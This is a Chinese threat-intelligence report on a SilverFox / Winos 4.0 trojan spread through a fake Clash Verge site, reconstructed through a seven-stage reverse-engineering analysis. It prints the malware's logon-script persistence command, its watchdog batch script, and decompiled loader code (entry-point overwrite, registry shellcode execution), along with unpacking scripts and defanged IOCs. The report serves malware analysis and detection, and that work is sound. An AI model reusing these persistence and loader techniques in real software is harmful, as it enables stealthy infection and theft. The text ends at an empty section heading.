# 威胁分析与披露报告：假冒 Clash Verge 中文 SEO 投毒投递银狐（SilverFox / Winos 4.0）七阶段木马全链路逆向剖析

!!! warning "警告"
    本文记录一起真实在野攻击事件的完整应急取证与静态逆向脱壳过程。文中涉及的恶意域名、载荷分发 URL、C2 地址均已采用 `hxxps` / `[.]` 方式脱敏，仅供威胁情报共享、检测规则编写与安全研究使用。**切勿在生产环境或未隔离主机上访问相关地址或执行样本文件。**

---

## 执行摘要（Executive Summary）

2026 年 12 月 20 日，笔者在终端使用 `ossutil` 向阿里云 OSS 上传文件时，连续触发 `403 InvalidSecurityToken` 与 `403 SignatureDoesNotMatch` 错误。对命令行参数进行逐字节核对后，发现剪贴板中的临时 STS Token 与 SecretKey 在粘贴瞬间被恶意进程静默篡改：凡匹配 `T[1-9A-HJ-NP-Za-km-z]{33}` 的 34 字节子串均被原地替换为合法的 **TRON（TRC-20）加密货币钱包地址** `TNuw64LCEWKSKS58Cvx3CUtGoCYaoknXC8`。

经主机侧完整取证（结合浏览器数据库、注册表、卷影副本 VSS 无损样本提取）与全链路纯静态逆向脱壳，最终还原出一条自 **2026 年 8 月 2 日** 潜伏长达 **140 天**、横跨 **7 个执行阶段**、并经历 **4 代远控实例演进** 的完整 **银狐（SilverFox / Winos 4.0）** 攻击链：

- **初始投毒**：Bing 中国区搜索 `clash` 命中高仿钓鱼落地页 `hxxps://clash-verge[.]co/`，下载跳转至随机一次性载荷分发域 `hxxps://dy.asfsafffsa[.]xyz/p7/Clash-X64.zip`。
- **诱饵与对抗免杀**：捆绑版无签名 Inno Setup 安装包正常部署可运行的 Clash Verge v2.5.2 作掩护，23 秒后后台静默投放 `%LOCALAPPDATA%\Chatwork\`；利用冷门登录脚本键 `HKCU\Environment\UserInitMprLogonScript` + `conhost.exe --headless` 持久化，以 UTF-16LE 混淆批处理 `repair.bat` 现场拼接拆分后的恶意 DLL（`package` 2 字节 `MZ` 头 + `fixpp` 88,574 字节主体），并辅以 10 秒轮询看门狗对抗查杀。
- **无文件与多层脱壳**：白利用程序 `update-driver.exe` 侧加载 `UpdateDriverSdk.dll`，在 `DllMain` 中通过 PEB + FNV-1a 32-bit API Hash 动态定位并覆写宿主自身 OEP（550 B Stub），规避 Loader Lock 死锁与远程线程检测；OEP Stub 从 `HKCU\Console\Channel` 读取 13,871 B 加密载荷，经 `XOR 0x4F`、两轮 `EgeBalci/sgn` 多态壳（含 `eb 05` 反线性反汇编花指令与反向累加反馈异或）还原出 32 位 PIC 加载器，再以 `lowbias32`（种子 `0xC0DEFACE`）解密 464 B `DMV2` 配置块（C2：`35.71.177[.]164`，隐藏目录兼密钥：`411A6E8B0000BCFA`）。
- **最终载荷与持续演进**：解密 `C:\ProgramData\411A6E8B0000BCFA\0`（217,412 B）并按标准 **`aPLib`** 解压后，得到 **388,096 B（379.0 KB）** 核心 PE（SHA-256：`90EA41E3C82116897B3BFF9B9FC2C8BD5ACDBE2DAD533E6D63746D19B928B34E`，脱壳落盘即触发 Microsoft Defender 实时拦截 `Trojan:Win32/NetLoader.SK!MTB`），集成剪贴板劫持、`KEYLOG`、`SCREENSHOT`、浏览器数据窃取、命令行远控与模块化插件框架；8 月至 12 月间远控持续向宿主机迭代 3 代 64 位加载器及 176 KB 64 位插件 `Modules\x64\71347E41.bin`。

---

## 一、事件发现与现场取证

### 1.1 异常暴露：剪贴板劫持正则缺陷误伤云凭据

在执行阿里云 OSS 上传命令时，STS 临时凭据中的 `-k`（AccessKeySecret）与 `-t`（SecurityToken）在从浏览器复制到终端后发生不可逆损坏。提取反复出现的异常字符串 `TNuw64LCEWKSKS58Cvx3CUtGoCYaoknXC8` 进行校验：

- 字符集严格落在 Bitcoin/TRON Base58 字母表内（排除 `0/O/I/l`），总长 **34 字符**，首字母为 `T`；
- Base58 解码得 25 字节，首字节为 **`0x41`**（TRON 主网地址版本号），后 4 字节与前 21 字节的 `SHA256(SHA256(payload))[:4]` 校验和完全一致——确认为有效 **TRON（TRC-20）钱包地址**。

导致云凭据损坏的根因在于攻击者的剪贴板替换逻辑存在显著工程缺陷：**仅匹配 `T[1-9A-HJ-NP-Za-km-z]{33}` 子串，既未限定词边界（`\b`），也未对原字符串做 Base58Check 校验**。当长 Base64/字母数字 Token 中恰好出现 `T` 后接 33 个符合 Base58 字符集的连续片段时，木马即将其原地替换为攻击者钱包地址，反而直接暴露了自身潜伏 140 天的行踪。

### 1.2 动态探针、看门狗对抗与卷影副本（VSS）样本固定

1. **避免自触发的动态验证**：若直接手动复制一个形如 `T111...111` 的测试地址，剪贴板在粘贴进终端前已被篡改，调用 `user32!GetClipboardOwner` 会误报为终端进程本身。改用 PowerShell 在运行时动态拼接测试串后写入剪贴板：

    ```powershell
    Set-Clipboard ('T' + ('1' * 33)); Start-Sleep -Milliseconds 1000; Get-Clipboard
    ```

    实测 1 秒内剪贴板即被改写为 `TNuw64LCEWKSKS58Cvx3CUtGoCYaoknXC8`，稳定复现劫持行为。

2. **进程排查与看门狗识别**：枚举非系统目录可执行文件后定位到 `%LOCALAPPDATA%\Chatwork\update-driver.exe`。单独终止该进程后，短时间内即以新 PID 复活；继续检索包含 `Chatwork` 的命令行，发现常驻看门狗进程 `cmd.exe /c %LOCALAPPDATA%\Chatwork\repair.bat`。**按「先杀看门狗 `cmd.exe`、再杀 `update-driver.exe`」顺序终止后，剪贴板测试立即恢复正常**。
3. **无损样本保全**：由于应急处置先清除了活跃木马目录，随后通过 `vssadmin list shadows` 发现系统存在感染期间创建的卷影副本（`HarddiskVolumeShadowCopy4`），利用符号链接只读挂载卷影卷，将 `%LOCALAPPDATA%\Chatwork\` 下全部 **9 个样本**无损提取并附加 `.sample` 后缀隔离保存，同步导出 `HKCU\Console\Channel` 二进制值、假 Clash 目录及 `C:\Windows\Prefetch` 预读记录用于离线静态分析。

### 1.3 初始感染源溯源：Edge 数据库秒级时间线还原

对比时间锚点发现，受害主机上的 Firefox 安装于 `2026-08-02 12:28`，晚于木马落地时间（`12:23:52`）约 5 分钟，由此锁定初始下载发生在 Edge 浏览器。只读解析 `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\History`（SQLite `urls`、`visits`、`downloads`、`downloads_url_chains` 表）后，完整复原了感染前后的精确秒级轨迹：

- `12:21:32`：在 `cn.bing.com` 搜索关键词 `clash`；
- `12:21:40`：点击搜索结果进入钓鱼落地页 **`hxxps://clash-verge[.]co/`**（网页标题伪装为「Clash 客户端下载中心 - Windows/macOS/Linux/Android 全平台支持」）；
- `12:22:13`：点击页面下载按钮，新标签页直接跳转至随机一次性域名 **`hxxps://dy.asfsafffsa[.]xyz/p7/Clash-X64.zip`** 并下载 `Clash-X64.zip`；
- `12:23:06–09`（下载 53 秒后）：解压并运行包内安装器，在 `C:\Program Files (x86)\Clash\` 释放诱饵软件；
- `12:23:29`：诱饵版 Clash Verge 启动并生成用户配置目录；
- `12:23:52`（启动 23 秒后）：后台静默释放 `%LOCALAPPDATA%\Chatwork\` 与 `C:\ProgramData\411A6E8B0000BCFA\`；
- `12:23:54`：写入 `%LOCALAPPDATA%\update.log`（内容仅 `OK` 两个字节），标志首阶段部署完成。

---

## 二、七阶段攻击链全景与 140 天演进时间线

```mermaid
flowchart TD
    S0["Stage 0 · SEO 投毒 (2026-08-02 12:21~12:23)<br/>Bing 搜索 clash -> hxxps://clash-verge[.]co/<br/>跳转下载 hxxps://dy.asfsafffsa[.]xyz/p7/Clash-X64.zip"]
    Decoy["诱饵伪装 (12:23:06~12:23:29)<br/>Inno Setup 释放无签名 Clash v2.5.2<br/>正常弹出代理界面完成社会工程学掩护"]
    S1["Stage 1 · 隐蔽驻留与 PE 拆分 (12:23:52)<br/>HKCU\Environment\UserInitMprLogonScript + conhost --headless<br/>repair.bat (UTF-16LE混淆): copy /b package(2B)+fixpp -> UpdateDriverSdk.dll<br/>10秒周期 tasklist 看门狗持续拉活 update-driver.exe"]
    S2["Stage 2 · DLL 侧加载与宿主 OEP 覆写<br/>update-driver.exe 加载 UpdateDriverSdk.dll<br/>DllMain: PEB + FNV-1a Hash -> K32GetModuleInformation<br/>WriteProcessMemory 覆写宿主 OEP (550B 0x10013D88..0x10013FAE)"]
    S3["Stage 3 · 注册表无文件加载 (sub_10013E4F)<br/>动态加载 advapi32/msvcrt -> 读取 HKCU\Console\Channel (13,871 B)<br/>单字节 XOR 0x4F -> VirtualAlloc(RWX) 执行 -> Sleep(1000) 保活"]
    S4["Stage 4 · 两轮 EgeBalci/sgn 多态壳解码<br/>Round 1 (13,871 -> 13,699 B): call 0x35B6 -> 10×DWORD 变换 + 反向反馈 XOR (al=0x71)<br/>Round 2 (13,699 -> 13,554 B): call 0x351C (含 eb 05 花指令) -> 反向反馈 XOR (dl=0xB7)"]
    S5["Stage 5 · 32位 PIC 加载器与 DMV2 配置解析<br/>搜索标记 '%@)!#!$' -> lowbias32 (种子 0xC0DEFACE) 解密 464B DMV2<br/>提取 C2: 35.71.177[.]164 | 目录/密钥: 411A6E8B0000BCFA<br/>SHGetFolderPathA(35) 定位本地缓存, 失败则 WSAStartup 连 C2"]
    S6["Stage 6 · 隐藏缓存解密与 aPLib 解压<br/>读取 C:\ProgramData\411A6E8B0000BCFA\0 (217,412 B)<br/>16B 重复密钥异或 -> aPLib 比特流解压 -> 388,096 B PE"]
    S7["Stage 7 · 银狐 / Winos 4.0 核心远控与 4 代演进<br/>TRON 剪贴板劫持 / KEYLOG / SCREENSHOT / 浏览器窃密 / cmd.exe<br/>2026-10 ~ 2026-12 迭代 3 代 x64 实例及 176KB 插件 71347E41.bin"]

    S0 --> Decoy
    S0 --> S1
    S1 --> S2
    S2 --> S3
    S3 --> S4
    S4 --> S5
    S5 --> S6
    S6 --> S7
```

### 140 天四代演进对照表

| 代次 | 首次落地时间 | `%LOCALAPPDATA%\Chatwork\` 入口样本 | `C:\ProgramData\` 对应隐藏目录 | 架构与主载荷 | 观测到的远控运维与插件痕迹 |
| :---: | :--- | :--- | :--- | :--- | :--- |
| **Gen 1** | `2026-08-02 12:23` | `update-driver.exe` + `UpdateDriverSdk.dll` + `repair.bat` | `411A6E8B0000BCFA` | x86 文件 `0`（217,412 B） | `ACLIPBOARD`（08-18）、`LOGIN_OVERRIDE`（10-21，97 B）、`BCLIPBOARD`（11-10，2,364 B）、`AFILTER`（12-07）、`GROUP`（12-10） |
| **Gen 2** | `2026-10-09 13:13` | `WinConnectHealthScanner.exe`（1,971,322 B） | `670C94B700006A05` | x64 文件 `1`（262,046 B） | **`Modules\x64\71347E41.bin`**（12-03，176,136 B）、`index.dat`（12-09，54 B）、`BCLIPBOARD`（12-07，2,364 B）、`ACLIPBOARD`（11-03） |
| **Gen 3** | `2026-10-21 13:50` | `WinNetHealth.exe`（1,751,121 B） | `5CF0379E00002140` | x64 文件 `1`（262,046 B） | `Modules\x64\index.dat`（20 B）、`GROUP`（4 B）、`REMARK`（6 B）、`INSTALL_TIME`（38 B） |
| **Gen 4** | `2026-12-10 16:30` | `WinCoreWorkerHealthlts.exe`（2,411,520 B） | `5A250A620000DB7B` | x64 文件 `1`（262,446 B） | **`AFILTER`（17,640 B，大规模筛选规则表）**、`Modules\x64\index.dat`（20 B） |

---

## 三、分阶段深度逆向技术剖析

### Stage 0：SEO 投毒与伪装安装包鉴别

开源项目 Clash Verge Rev 的官方发布渠道仅为 [github.com/clash-verge-rev/clash-verge-rev](https://github.com/clash-verge-rev/clash-verge-rev) 与 [clash-verge-rev.github.io](https://clash-verge-rev.github.io/)。对比正版与本次捕获的钓鱼重打包版本，存在多处清晰鉴别特征：

| 鉴别维度 | 正版 Clash Verge Rev | 本次捕获的钓鱼重打包版 |
| :--- | :--- | :--- |
| 分发入口 | GitHub Releases | Bing SEO 钓鱼站 `clash-verge[.]co` → `dy.asfsafffsa[.]xyz/p7/Clash-X64.zip` |
| 安装器类型 | NSIS / MSI（64 位） | **Inno Setup**（生成 `unins000.exe` 3,504,983 B + `unins000.dat` 6,401 B） |
| 默认安装路径 | `C:\Program Files\Clash Verge\` | 异常 32 位路径 **`C:\Program Files (x86)\Clash\`** |
| 注册表卸载信息 | 含规范 Publisher / URL | `Wow6432Node\...\Uninstall`：`DisplayName = Clash version 2.5.2.0`，`Publisher` 与 `URLInfoAbout` 均为空 |
| 文件状态与伴随物 | 无额外目录或日志标记 | `clash-verge.exe`（48,395,264 B）Authenticode `NotSigned`，伴随写入 `%LOCALAPPDATA%\update.log`（`OK`） |

---

### Stage 1：登录脚本持久化、编码混淆批处理与 PE 头拆分免杀

#### 1.1 冷门登录脚本持久化（MITRE T1037.001）
木马规避了 `Run`/`RunOnce`、启动文件夹、Windows 服务及计划任务等高频巡检点，改为向当前用户环境键 `HKCU\Environment` 写入 `UserInitMprLogonScript`：

```text
cmd.exe /c start "" "%LOCALAPPDATA%\Chatwork\WinConnectHealthScanner.exe";conhost.exe --headless "%LOCALAPPDATA%\Chatwork\WinCoreWorkerHealthlts.exe"
```

该键值在用户交互式登录阶段由 `userinit.exe` 自动解析执行，无需管理员权限即可生效；其中第二个子进程显式通过 `conhost.exe --headless` 启动，彻底抑制控制台窗口闪烁。

#### 1.2 UTF-16LE 混淆 `repair.bat` 与拆分 PE 现场重组
直接用支持 BOM 自动检测的编辑器或 PowerShell `Get-Content` 查看 `%LOCALAPPDATA%\Chatwork\repair.bat`（368 B）时，输出为乱码汉字（`挦獬...`）。其原理为典型的 **批处理编码混淆技巧**：文件开头嵌入特定前缀（如 `FF FE` 字节序干扰与 `&cls`），诱导文本分析器与部分静态扫描引擎按 UTF-16LE 解码出无意义宽字符，而 `cmd.exe` 在跳过首行错误后仍按 ANSI/ASCII 正常解释后续指令。按单字节流还原其完整逻辑如下：

```bat
@echo off
%windir%\System32\cmd.exe /c copy /b %LocalAppData%\Chatwork\package+%LocalAppData%\Chatwork\fixpp %LocalAppData%\Chatwork\UpdateDriverSdk.dll
start %LocalAppData%\Chatwork\update-driver.exe

:x
tasklist /nh|find /i "update-driver.exe"
if ERRORLEVEL 1 start /D "%LocalAppData%\Chatwork\" update-driver.exe
choice /t 10 /d y /n >nul
goto x
```

此处采用了两项典型对抗手段：

- **PE 魔数拆分免杀**：攻击者将 88,576 B 的恶意 `UpdateDriverSdk.dll` 切分为 **`package`（仅 2 字节，即 `4D 5A` / `MZ`）** 与 **`fixpp`（剩余 88,574 字节）** 两个落地文件，使其在静态落盘阶段均不构成完整 PE 结构；运行时再以 `copy /b` 原地拼接复原。
- **10 秒保活看门狗**：利用系统自带 `tasklist` 与 `choice /t 10` 构成无额外依赖的无限守护循环，导致常规应急人员若仅终止 `update-driver.exe` 进程，10 秒内即会重新拉起。

---

### Stage 2：`UpdateDriverSdk.dll` 侧加载与无 Loader Lock 死锁的 OEP 覆写

白利用宿主 `update-driver.exe`（1,176,440 B）启动时按 DLL 搜索顺序侧加载同目录的 `UpdateDriverSdk.dll`（88,576 B）。IDA 静态反编译 `DllMain` 揭示了其高度工程化的无导入表加载与入口劫持机制：

#### 2.1 PEB 模块遍历与 32 位 FNV-1a API Hash
为隐藏敏感导入函数，`DllMain` 直接读取 `NtCurrentPeb()->Ldr->InMemoryOrderModuleList` 遍历已加载模块，并解析模块导出表，对名称计算 **32 位 FNV-1a 哈希**（偏移基数 `0x811C9DC5` / `-2128831035`，质数 `0x01000193` / `16777619`）。需注意实现细节：**模块名先将 ASCII 大写字母 `(uint8)(c - 65) <= 0x19` 转为小写后再哈希，而导出函数名保持大小写敏感**。

Python 验算与反编译常量 100% 吻合：

| 目标名称 | 大小写处理 | 反编译有符号整型 | 32 位十六进制哈希 |
| :--- | :--- | ---: | :--- |
| `kernel32.dll` | 转小写 | `-1545144637` | `0xA3E6F6C3` |
| `LoadLibraryA` | 原样 | `1404176143` | `0x53B2070F` |
| `GetProcAddress` | 原样 | `-118204635` | `0xF8F45725` |

随后通过解析出的 `LoadLibraryA` + `GetProcAddress` 动态获取 `GetCurrentProcess`、`GetModuleHandleW`、`WriteProcessMemory` 与 `Sleep`。

#### 2.2 绕过 Windows Loader Lock 的宿主 OEP 内存覆写
在 `DllMain(DLL_PROCESS_ATTACH)` 期间，当前进程持有操作系统 **Loader Lock**，直接在此阶段创建线程或初始化 Winsock 极易导致死锁，且 `CreateRemoteThread` / 新线程入口点指向非映像区容易触发 EDR 告警。该样本采用了极其隐蔽的 **宿主 OEP 覆写（EntryPoint Overwrite）** 技术：

```c
if (fdwReason != DLL_PROCESS_ATTACH)
    return TRUE;

HMODULE hHost = pGetModuleHandleW(NULL);        // 获取白程序 update-driver.exe 基址
HANDLE  hProc = pGetCurrentProcess();
MODULEINFO modinfo;                             // 32位布局: [0]=lpBaseOfDll, [1]=SizeOfImage, [2]=EntryPoint
K32GetModuleInformation(hProc, hHost, &modinfo, 0x0C);

// 将 DLL 内置的 550 字节 Shellcode Stub (0x10013D88..0x10013FAE) 拷贝至栈缓冲
memcpy(stub_buf, unk_10013D88, 548);
*(uint16_t *)(stub_buf + 548) = locret_10013FAC;

// 直接覆写宿主程序 OEP，随后 DllMain 正常返回 TRUE
pWriteProcessMemory(pGetCurrentProcess(), modinfo.EntryPoint, stub_buf, 550, &written);
return TRUE;
```

当 Windows 加载器完成所有静态依赖 DLL 的初始化、**释放 Loader Lock** 并准备跳转至白程序 `update-driver.exe` 的原入口点时，CPU 控制流便无缝落入这 **550 字节** 恶意 Stub，全程无额外线程创建、无跨进程注入行为。

---

### Stage 3：550 字节 OEP Stub 与注册表无文件载荷读取

在 IDA 中将 `0x10013D88..0x10013FAE` 强制按 32 位 x86 代码反编译，主入口 `sub_10013E4F` 是一个精悍的无文件注册表加载器，所有 API 均通过内部解析器 `sub_10013DB2(hash)` 获取：

| `sub_10013DB2` 哈希参数（有符号 / 十六进制） | 所属 DLL | 还原出的目标 API |
| :--- | :--- | :--- |
| `-122220403` / `0xF8B7108D` | `kernel32.dll` | `LoadLibraryA` |
| `-1638234061` / `0x9E5A8833` | `kernel32.dll` | `VirtualAlloc` |
| `140053415` / `0x08590BA7` | `kernel32.dll` | `Sleep` |
| `1737806576` / `0x6794D2F0` | `advapi32.dll` | `RegOpenKeyExA` |
| `-1409089270` / `0xAC03010A` | `advapi32.dll` | `RegQueryValueExA` |
| `-177512660` / `0xF56B5F2C` | `advapi32.dll` | `RegCloseKey` |
| `-856692833` / `0xCCEFE79F` | `msvcrt.dll` | `malloc` |
| `-822598283` / `0xCEF82575` | `msvcrt.dll` | `memcpy` |
| `1083955450` / `0x409BD8FA` | `msvcrt.dll` | `free` |

其核心执行流程可等价还原为：

```c
char *buf = malloc(40960); // 0xA000
// -2147483647 == 0x80000001 == HKEY_CURRENT_USER, KEY_QUERY_VALUE == 1
if (RegOpenKeyExA(HKEY_CURRENT_USER, "Console", 0, KEY_QUERY_VALUE, &hKey) == 0) {
    DWORD size = 40960;
    if (RegQueryValueExA(hKey, "Channel", NULL, NULL, buf, &size) == 0) {
        void *exec = VirtualAlloc(NULL, size, MEM_COMMIT, PAGE_EXECUTE_READWRITE); // 0x1000, 0x40
        if (exec) {
            for (DWORD i = 0; i < size; ++i)
                buf[i] ^= 0x4F;          // 单字节 XOR 0x4F 解密
            memcpy(exec, buf, size);
            ((void (*)(void))exec)();    // 转入 Stage 4 Shellcode
            for (;;) Sleep(1000);        // 挂起宿主进程保活
        }
    }
    RegCloseKey(hKey);
}
free(buf);
```

攻击者特意将载荷伪装为 `HKCU\Console\Channel`（`REG_BINARY`，实测长度 **13,871 B** / `0x362F`）。由于 `HKCU\Console` 下默认存在 30 余项合法终端配色与字号配置（`ColorTable00..15`、`FaceName` 等），额外混入一个 `Channel` 二进制值极具迷惑性。

---

### Stage 4：两轮 `EgeBalci/sgn`（Shikata Ga Nai）多态壳静态脱壳

对 `HKCU\Console\Channel` 执行 `XOR 0x4F` 后，头部 16 字节为：

```text
E8 B1 35 00 00 C1 DA 00 EB 05 31 D4 E1 31 0F B2
```

其中 `E8 B1 35 00 00` 为 `call 0x35B6`（`0x0005 + 0x35B1`），这是开源多态编码器 **`EgeBalci/sgn`**（Go 实现的 Shikata Ga Nai 变种，采用 `-c 2` 两轮嵌套编码）的标志性结构：**头部 5 字节 `call` 跳至尾部解密 Stub，将紧随其后的返回地址压栈，尾部 Stub 先原地解密 40 字节内层解码循环，再跳回执行反向累加反馈异或解出下一层**。

#### 4.1 第一轮 SGN 脱壳（`13,871 B → 13,699 B`）

1. **头部跳转与尾部 Stub（`0x35B6..0x362E`，121 B）**：
    - `0x0005` 处 `C1 DA 00` 为无副作用花指令 `rcr edx, 0`；`0x0008` 处 `EB 05`（`jmp 0x000F`）跳过 5 字节填充。
    - 尾部函数 `sub_35B6` 弹出返回地址 `v3 = 0x0005` 至 `edx`，对 `0x000F..0x0036`（`v3+10` 至 `v3+46`，共 40 字节）依次执行 10 个 DWORD 变换，再 `jmp edx` 回到 `0x0005 → 0x000F`：

    | 相对 `base=0x05` 偏移 | 文件偏移 | DWORD 逆向还原操作 |
    | :--- | :--- | :--- |
    | `+10` (`+0x0A`) | `0x000F` | `x ^= 0x7B0D7C59` |
    | `+14` (`+0x0E`) | `0x0013` | `x = ~x` |
    | `+18` (`+0x12`) | `0x0017` | `x -= 0x238DE89E` (`596502686`) |
    | `+22` (`+0x16`) | `0x001B` | `x -= 0x16849CE8` (`377789672`) |
    | `+26` (`+0x1A`) | `0x001F` | `x ^= 0xB8A6DF4B` |
    | `+30` (`+0x1E`) | `0x0023` | `x -= 0x19E07285` (`434139781`) |
    | `+34` (`+0x22`) | `0x0027` | `rol32(x, 56)`（等价 `rol32(x, 24)`） |
    | `+38` (`+0x26`) | `0x002B` | `rol32(x, 75)`（等价 `rol32(x, 11)`） |
    | `+42` (`+0x2A`) | `0x002F` | `ror32(x, 187)`（等价 `ror32(x, 27)`） |
    | `+46` (`+0x2E`) | `0x0033` | `x -= 0x0909A268` (`151626344`) |

2. **内层反馈异或循环反汇编（`0x000F..0x0032`）**：
    静态应用上述 10 条变换后，以 `objdump -D -b binary -m i386 -M intel` 反汇编 `0x000F..0x0036`，完整还原出标准 SGN 反向累加反馈异或循环：

    ```asm
    0000000f: eb 05                   jmp    0x16
    00000011: 68 4d e0 d6 61          push   0x61d6e04d          ; 被跳过的 5B 花指令
    00000016: e8 00 00 00 00          call   0x1b                ; Get-PC
    0000001b: 5e                      pop    esi                 ; esi = 0x1B
    0000001c: b9 83 35 00 00          mov    ecx, 0x3583         ; 密文长度 = 13,699 B
    00000021: b0 71                   mov    al, 0x71            ; 初始种子 al = 0x71
    00000023: 30 84 0e 17 00 00 00    xor    BYTE PTR [esi+ecx+0x17], al
    0000002a: 02 84 0e 17 00 00 00    add    al, BYTE PTR [esi+ecx+0x17] ; 密文反馈更新密钥
    00000031: e2 f0                   loop   0x23
    ```

    边界校验：`esi + ecx + 0x17` 当 `ecx` 从 `0x3583` 递减至 `1` 时，精确扫描 **`0x35B5` → `0x0033`**（紧接 `loop 0x23` 之后至 `sub_35B6` 前一字节，一字节不差），解出 13,699 字节。

#### 4.2 第二轮 SGN 脱壳与反反汇编对抗（`13,699 B → 13,554 B`）

第一轮解出的前 5 字节再次呈现 `E8 17 35 00 00`（`call 0x351C`），确认样本经过两轮嵌套 SGN 编码。尾部 Stub 位于 `0x351C..0x3582`（103 B），并加入典型的 **反线性反汇编花指令（Opaque Short Jumps）**：

- 尾部 Stub 内多处插入 `EB 05`（`jmp +5`），紧跟精心构造的多字节虚假指令前缀（如 `D9 B0 ...`、`01 0C C6 ...`、`19 81 ...`），导致 `objdump` 等线性扫描反汇编器持续错位（将有效指令吞入虚假操作数）。
- 改按真实控制流逐字节跟踪、手动跳过每个 `EB 05` 后的 5 字节垃圾数据后，精确还原出第二轮 10 个连续 DWORD 变换（以 `pop edi` 得到的 `edi = 0x0005` 为基址，覆盖 `[edi+0x01]` 至 `[edi+0x25]`，即 `0x0006..0x002D`，结尾 `jmp edi` 经 `0x0005: f5 (cmc)` 落入 `0x0006`）：
    `NOT`、`ROL 0x8F`、`NOT`、`SUB 0xD7154387`、`ROR 0x45`、`ADD 0xB0546C59`、`NOT`、`ADD 0x0E62B0A9`、`NOT`、`ROR 0x0D`。
- 解出的第二轮内层循环位于 `0x0006..0x0029`（`0x0006: eb 05 -> 0x000D: call 0x12; pop ebx; mov ecx, 0x34F2; mov dl, 0xB7`），反向累加反馈异或精确扫描 `0x351B → 0x002A`，吐出 **13,554 字节**明文。
- 验证明文头部 16 字节：

    ```text
    83 ee 00 55 8b ec 81 ec 70 02 00 00 53 56 e8 d0
    ```

    反汇编为 `sub esi, 0; push ebp; mov ebp, esp; sub esp, 0x270; push ebx; push esi; call ...`——标准的 MSVC 编译 32 位 x86 函数序言，至此两轮 SGN 多态壳完全剥离。

#### 4.3 可复现的一键静态脱壳脚本（Stage 3 → Stage 5）

```python
import struct

M = 0xFFFFFFFF
rol = lambda x, n: ((x << (n & 31)) | (x >> (32 - (n & 31)))) & M
ror = lambda x, n: ((x >> (n & 31)) | (x << (32 - (n & 31)))) & M

def unpack_sgn_two_rounds(channel_raw: bytes) -> bytes:
    # Stage 3: 单字节 XOR 0x4F
    b1 = bytearray(x ^ 0x4F for x in channel_raw)

    # Stage 4 Round 1: 10×DWORD 还原 (base=0x05)
    ops1 = [
        (10, lambda x: x ^ 0x7B0D7C59), (14, lambda x: (~x) & M),
        (18, lambda x: (x - 0x238DE89E) & M), (22, lambda x: (x - 0x16849CE8) & M),
        (26, lambda x: x ^ 0xB8A6DF4B), (30, lambda x: (x - 0x19E07285) & M),
        (34, lambda x: rol(x, 56)), (38, lambda x: rol(x, 75)),
        (42, lambda x: ror(x, 187)), (46, lambda x: (x - 0x0909A268) & M),
    ]
    for off, fn in ops1:
        v = struct.unpack_from("<I", b1, 5 + off)[0]
        struct.pack_into("<I", b1, 5 + off, fn(v))
    al = 0x71
    for ecx in range(0x3583, 0, -1):
        idx = 0x1B + ecx + 0x17
        b1[idx] ^= al
        al = (al + b1[idx]) & 0xFF
    b2 = bytearray(b1[0x33 : 0x33 + 0x3583])

    # Stage 4 Round 2: 10×DWORD 还原 (base=0x05)
    ops2 = [
        (0x01, lambda x: (~x) & M), (0x05, lambda x: rol(x, 0x8F)),
        (0x09, lambda x: (~x) & M), (0x0D, lambda x: (x - 0xD7154387) & M),
        (0x11, lambda x: ror(x, 0x45)), (0x15, lambda x: (x + 0xB0546C59) & M),
        (0x19, lambda x: (~x) & M), (0x1D, lambda x: (x + 0x0E62B0A9) & M),
        (0x21, lambda x: (~x) & M), (0x25, lambda x: ror(x, 0x0D)),
    ]
    for off, fn in ops2:
        v = struct.unpack_from("<I", b2, 5 + off)[0]
        struct.pack_into("<I", b2, 5 + off, fn(v))
    dl = 0xB7
    for ecx in range(0x34F2, 0, -1):
        idx = 0x12 + ecx + 0x17
        b2[idx] ^= dl
        dl = (dl + b2[idx]) & 0xFF
    return bytes(b2[0x2A : 0x2A + 0x34F2])  # 13,554 B Stage 5 PIC Stager
```

---

### Stage 5：32 位 PIC 加载器与 `DMV2` 加密配置结构解析

对 `stage5_plaintext.bin`（13,554 B）运行 `strings` 仅出现 `scrif`、`servf`、`clief`、`prof`、`nonf`、`keyj` 等零散片段与末尾的 `%@)!#!$`——这是典型的 **x86 栈字符串（Stack Strings）混淆**（编译器将字符串拆为 16/32 位立即数压栈，16 位操作数前缀 `0x66` 在 ASCII 中恰好呈现为字母 `f`）。在 IDA 中以 32-bit x86 binary 载入并从 `0x0003` 反编译主函数 `sub_3`，完整行为如下：

#### 5.1 标记定位与 `lowbias32`（`0xC0DEFACE`）配置解密

1. 从自身起始位置线性搜索 99,000 字节，定位 7 字节定界符 **`%@)!#!$`**（`25 40 29 21 23 21 24`），紧随其后的 **464 字节**（`0x1D0`）为加密配置块。
2. 调用 `sub_889(cfg, 464, 0xC0DEFACE)` 按字节异或流密码解密。反编译密钥流生成函数 `sub_855(seed, index)`：

    ```c
    char __cdecl sub_855(int a1, int a2) {
        unsigned int x = a1 - 1640531527 * a2; // a1 = 0xC0DEFACE, step = -0x61C88647 (+0x9E3779B9)
        x = (x ^ (x >> 16)) * 2146121005u;     // 0x7FEB352D (Chris Wellons lowbias32 常量 1)
        x = (x ^ (x >> 15)) * 0x846CA68Bu;     // -2073254261 (Chris Wellons lowbias32 常量 2)
        return (char)(x ^ (x >> 16));
    }
    ```

    算法结构一目了然：以程序员彩蛋常量 **`0xC0DEFACE`** 为种子、32 位黄金分割常量 **`0x9E3779B9`** 步进，再送入经典的 **`lowbias32` 整数雪崩哈希**生成字节密钥流。

#### 5.2 解密后的 `DMV2` 配置结构体布局（464 字节）
主函数随后校验 `*cfg == 0x32564D44`（`"DMV2"`）、`cfg[1] == 464`、`cfg[2] == 2`。静态解密得到的完整明文关键字段如下：

| 偏移 | 类型 | 实测解密值 | 字段含义 |
| :--- | :--- | :--- | :--- |
| `+0x000` (`0`) | `uint32` | `0x32564D44` (`"DMV2"`) | 配置块魔数 |
| `+0x004` (`4`) | `uint32` | `464` (`0x01D0`) | 结构体总字节长度 |
| `+0x008` (`8`) | `uint32` | `2` | 配置协议版本号 |
| `+0x00C` (`12`) | `char[]` | **`35.71.177[.]164`** | C2 回连服务器 IP |
| `+0x10B` (`267`) | `char[30]` | **`411A6E8B0000BCFA`** | `ProgramData` 隐藏目录名 **兼** 下一阶段循环异或密钥 |
| `+0x147` (`327`) | `char[7]` | `%@)!#!$` | 尾部校验标记 |

#### 5.3 本地缓存优先与 Winsock C2 兜底机制

